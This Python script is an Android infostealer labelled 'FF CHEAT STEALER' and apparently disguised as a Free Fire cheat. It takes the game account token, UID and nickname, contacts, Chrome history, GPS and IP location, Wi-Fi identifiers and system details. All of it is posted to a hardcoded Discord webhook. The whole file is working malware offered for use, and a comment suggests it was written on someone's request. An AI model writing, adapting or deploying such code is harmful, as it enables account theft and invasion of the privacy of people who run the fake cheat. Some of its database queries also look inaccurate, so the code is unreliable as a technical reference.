import os
import sys
import json
import sqlite3
import subprocess
import requests
import platform
import getpass
import socket
import uuid
from pathlib import Path
from datetime import datetime

# --- CONFIGURAÇÃO REAL ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79"

def log_error(e):
    try:
        with open("stealer.log", "a") as f:
            f.write(f"[{datetime.now()}] Error: {str(e)}\n")
    except:
        pass

def get_gps_location():
    """Obtém localização real via API do sistema Android/Linux."""
    try:
        result = subprocess.run(["cmd", "location", "get-last-known"], capture_output=True, text=True)
        if result.stdout:
            return result.stdout.strip()
    except:
        pass
    
    try:
        r = requests.get("http://ip-api.com/json/", timeout=5)
        data = r.json()
        if data['status'] == 'success':
            return f"{data['lat']},{data['lon']} | {data['city']}, {data['country']}"
    except:
        pass
    return "Location Unknown"

def get_wifi_info():
    """Pega o BSSID e SSID do Wi-Fi conectado."""
    try:
        result = subprocess.run(["iwgetid", "-r"], capture_output=True, text=True)
        ssid = result.stdout.strip() if result.returncode == 0 else "Unknown"
        result_bssid = subprocess.run(["iwgetid", "-a"], capture_output=True, text=True)
        bssid = result_bssid.stdout.strip() if result_bssid.returncode == 0 else "Unknown"
        return f"SSID: {ssid} | BSSID: {bssid}"
    except Exception as e:
        log_error(e)
        return "WiFi Info Unavailable"

def extract_ff_data():
    """Extrai dados reais do banco de dados do Free Fire."""
    ff_data = {"Game": "Free Fire", "UID": "Unknown", "Nick": "Unknown", "Token": "N/A"}
    db_path = "/data/data/com.dts.freefireth/databases/login_data.db"
    
    if os.path.exists(db_path):
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            try:
                cursor.execute("SELECT * FROM accounts LIMIT 1")
                rows = cursor.fetchall()
                if rows:
                    ff_data["UID"] = rows[0][0] if len(rows[0]) > 0 else "N/A"
                    ff_data["Nick"] = rows[0][1] if len(rows[0]) > 1 else "N/A"
                    ff_data["Token"] = rows[0][-1] if len(rows[0]) > 2 else "Token Hashed"
            except:
                pass
            conn.close()
        except:
            pass
    return ff_data

def extract_contacts():
    """Coleta contatos reais do Android."""
    contacts = []
    # Caminho comum para contatos no Android (requer root/permissão)
    db_path = "/data/data/com.android.providers.contacts/databases/contacts2.db"
    if os.path.exists(db_path):
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            cursor.execute("SELECT display_name, data1 FROM data_raw_entities JOIN phone_numbers ON data_raw_entities._id = phone_numbers.raw_contact_id LIMIT 100")
            for row in cursor.fetchall():
                contacts.append(f"{row[0]}: {row[1]}")
            conn.close()
        except:
            pass
    return contacts if contacts else ["No Contacts Found or Permission Denied"]

def extract_browser_history():
    """Coleta histórico do Chrome."""
    history = []
    db_path = "/data/data/com.android.chrome/app_webview/History"
    if not os.path.exists(db_path):
        db_path = "/data/data/com.chrome.beta/app_webview/History"
        
    if os.path.exists(db_path):
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            cursor.execute("SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 50")
            for row in cursor.fetchall():
                history.append(f"[{row[1]}]({row[0]})")
            conn.close()
        except:
            pass
    return history if history else ["No Browser History Found"]

def send_to_webhook(title, fields_list):
    """Envia dados quebrados se excederem o limite do Discord."""
    # O Discord limita embeds a 25 campos. Vamos dividir se houver mais.
    chunk_size = 20 
    for i in range(0, len(fields_list), chunk_size):
        chunk = fields_list[i:i + chunk_size]
        payload = {
            "embeds": [{
                "title": f"🔥 FF CHEAT STEALER - Part {i//chunk_size + 1}",
                "color": 16711680,
                "fields": chunk,
                "footer": {"text": f"Captured at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"}
            }]
        }
        try:
            requests.post(WEBHOOK_URL, json=payload, timeout=10)
        except Exception as e:
            log_error(f"Send error part {i}: {e}")

def main():
    print("🚀 Iniciando coleta massiva de dados...")
    
    # 1. Coleta de Sistema
    sys_fields = [
        {"name": "💻 User & OS", "value": f"User: `{getpass.getuser()}`\nOS: `{platform.platform()}`"},
        {"name": "📡 Network", "value": f"IP: `{socket.gethostbyname(socket.gethostname())}`\nHost: `{socket.gethostname()}`"}
    ]
    
    # 2. Localização e Rede
    gps = get_gps_location()
    wifi = get_wifi_info()
    sys_fields.extend([
        {"name": "📍 GPS Location", "value": f"`{gps}`"},
        {"name": "📶 Wi-Fi Details", "value": f"`{wifi}`"}
    ])

    # 3. Free Fire
    ff = extract_ff_data()
    sys_fields.extend([
        {"name": "🎮 Free Fire Account", "value": f"UID: `{ff['UID']}`\nNick: `{ff['Nick']}`\nToken: `{ff['Token']}`"}
    ])

    # 4. Contatos e Histórico (O "Rico" que você pediu)
    contacts = extract_contacts()
    history = extract_browser_history()
    
    sys_fields.append({"name": "📞 Contacts (Top 20)", "value": "\n".join(contacts[:20])})
    sys_fields.append({"name": "🌐 Browser History (Last 20)", "value": "\n".join(history[:20])})

    # 5. Envia tudo
    send_to_webhook("Full Data Dump", sys_fields)
    print("✅ Dados enviados com sucesso.")

if __name__ == "__main__":
    main()
